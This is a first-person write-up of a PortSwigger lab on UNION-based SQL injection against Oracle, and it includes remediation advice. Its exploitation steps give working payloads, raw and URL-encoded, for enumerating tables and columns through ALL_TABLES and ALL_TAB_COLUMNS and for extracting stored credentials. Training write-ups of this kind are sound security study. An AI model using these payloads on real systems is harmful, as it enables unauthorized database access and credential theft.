# Lab 06: SQL Injection Attack — Listing the Database Contents on Oracle

## Lab Information

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Vulnerability | SQL Injection |
| Difficulty | Practitioner |
| Database | Oracle |
| Status | Solved |
| Repository | PortSwigger SQL Injection |
| Lab URL | https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle |

---

## 1. Objective

The objective was to exploit a SQL injection vulnerability in the product category filter to enumerate database tables and columns, identify the application users table, retrieve user credentials, and authenticate as the administrator.

Unlike the previous non-Oracle database enumeration lab, this challenge required Oracle-specific database metadata and syntax.

## 2. Vulnerability Concept

SQL injection occurs when an application incorporates user-controlled input into an SQL query without properly validating or parameterizing it.

An attacker may manipulate the query to retrieve information beyond what the application intended to expose.

In this lab, the vulnerable parameter was:

```http
GET /filter?category=Gifts
```

By modifying the `category` parameter, I was able to inject additional SQL statements using the `UNION SELECT` operator.

The `UNION` operator combines the results of two or more SELECT statements. For the injection to work, both queries must return the same number of columns, with compatible data types in corresponding positions.

## 3. Methodology and Exploitation

### Step 1: Determine the Number of Columns

Before performing database enumeration, I needed to identify the number of columns returned by the original query.

I used the following payload:

```sql
Gifts' UNION SELECT 'abc','def' FROM dual--
```

URL-encoded payload:

```text
Gifts%27%20UNION%20SELECT%20%27abc%27%2C%27def%27%20FROM%20dual--
```

**Observation:**

- HTTP response: `200 OK`
- The response displayed both `abc` and `def`.
- The `DUAL` table was accepted.
- Both columns were capable of displaying text.

**Conclusion:**

The original query returned two columns, and both columns accepted string values.

### Step 2: Enumerate Database Tables

After confirming the column count, I used Oracle's `ALL_TABLES` data dictionary view to retrieve table names.

Payload:

```sql
Gifts' UNION SELECT table_name,NULL FROM all_tables--
```

URL-encoded payload:

```text
Gifts%27%20UNION%20SELECT%20table_name%2CNULL%20FROM%20all_tables--
```

**Observation:**

The response returned several Oracle database table names, including:

```text
APP_ROLE_MEMBERSHIP
APP_USERS_AND_ROLES
AUDIT_ACTIONS
PRODUCTS
USERS_HVYEKX
```

The table `USERS_HVYEKX` was particularly interesting because its name suggested that it contained application user information.

**Conclusion:**

I successfully enumerated database tables and identified a potential users table.

### Step 3: Enumerate Columns in the Users Table

Next, I needed to identify the columns inside `USERS_HVYEKX`.

Oracle provides the `ALL_TAB_COLUMNS` data dictionary view, which contains information about accessible table columns.

Payload:

```sql
Gifts' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS_HVYEKX'--
```

URL-encoded payload:

```text
Gifts%27%20UNION%20SELECT%20column_name%2CNULL%20FROM%20all_tab_columns%20WHERE%20table_name%3D%27USERS_HVYEKX%27--
```

**Observation:**

The response returned the following column names:

```text
EMAIL
PASSWORD_YIUPAV
USERNAME_AATXGA
```

**Conclusion:**

I identified the username and password columns required for credential extraction.

### Step 4: Extract User Credentials

With the table name and relevant column names identified, I constructed a UNION query to retrieve usernames and passwords.

Payload:

```sql
Gifts' UNION SELECT USERNAME_AATXGA,PASSWORD_YIUPAV FROM USERS_HVYEKX--
```

URL-encoded payload:

```text
Gifts%27%20UNION%20SELECT%20USERNAME_AATXGA%2CPASSWORD_YIUPAV%20FROM%20USERS_HVYEKX--
```

**Observation:**

The response displayed user account information retrieved from the identified table.

Sensitive credential values are deliberately excluded from this public write-up.

**Conclusion:**

The SQL injection vulnerability allowed me to retrieve authentication information from the application's users table.

### Step 5: Authenticate as Administrator

I used the administrator credentials retrieved through the SQL injection vulnerability to authenticate through the application's normal login interface.

The browser displayed:

```text
Congratulations, you solved the lab!
```

**Final Result: SOLVED**

---

## 4. Oracle-Specific SQL Concepts Learned

This lab introduced several important Oracle database concepts.

| Oracle Feature | Purpose |
|---|---|
| `DUAL` | A special one-row table commonly used for evaluating expressions and SELECT statements. |
| `ALL_TABLES` | Lists tables accessible to the current database user. |
| `ALL_TAB_COLUMNS` | Provides information about columns in accessible tables. |
| `UNION SELECT` | Combines results from multiple SELECT statements. |
| `NULL` | Provides a placeholder value when a corresponding column is not needed. |
| `--` | Begins a single-line SQL comment. |

### Important Difference: Oracle vs Non-Oracle Enumeration

In the previous lab, I used:

```sql
information_schema.tables
```

and:

```sql
information_schema.columns
```

For Oracle, I used:

```sql
all_tables
```

and:

```sql
all_tab_columns
```

This demonstrates why understanding database-specific syntax is important when exploiting SQL injection vulnerabilities.

---

## 5. Security Impact

An application vulnerable to this type of SQL injection may expose sensitive database information.

Potential consequences include:

- Unauthorised access to database tables.
- Exposure of usernames, email addresses, and passwords.
- Compromise of administrator accounts.
- Unauthorised access to application functionality.
- Potential compromise of other users' accounts if credentials are reused.

The impact depends on the database privileges available to the application's database account and the sensitivity of the exposed information.

## 6. Root Cause

The underlying issue is unsafe construction of SQL queries using user-controlled input.

When application input is directly incorporated into a database query, an attacker may alter the intended query structure and execute additional SQL operations.

## 7. Remediation

Developers should implement the following security controls:

1. **Use parameterized queries:** Bind user input as data rather than concatenating it into SQL statements.
2. **Apply input validation:** Validate input according to the expected format and business requirements.
3. **Follow least privilege:** Restrict database accounts to the minimum permissions required.
4. **Protect credentials:** Store passwords using strong, salted password-hashing algorithms rather than plaintext or reversible encryption.
5. **Implement secure error handling:** Avoid exposing database errors and internal database information to users.
6. **Conduct security testing:** Include SQL injection testing during development and security assessments.

## 8. Lessons Learned

Through this lab, I learned how to:

- Confirm the number of columns in an injectable SQL query.
- Test whether columns accept string values.
- Use Oracle's `DUAL` table in UNION-based injection.
- Enumerate accessible database tables using `ALL_TABLES`.
- Enumerate table columns using `ALL_TAB_COLUMNS`.
- Identify application user tables.
- Extract authentication information through UNION-based SQL injection.
- Understand the differences between Oracle and non-Oracle database enumeration.

**My biggest takeaway:** Successful SQL injection exploitation is not just about finding a vulnerable parameter. It requires understanding the database technology, identifying the query structure, enumerating the database systematically, and demonstrating the actual security impact.

---

## 9. References

- [PortSwigger: SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger: Examining the Database](https://portswigger.net/web-security/sql-injection/examining-the-database)
- [PortSwigger: SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [Oracle Database Documentation](https://docs.oracle.com/en/database/)

---

**Lab Status:** SOLVED

**Next:** SQL Injection UNION Attack — Determining the Number of Columns.
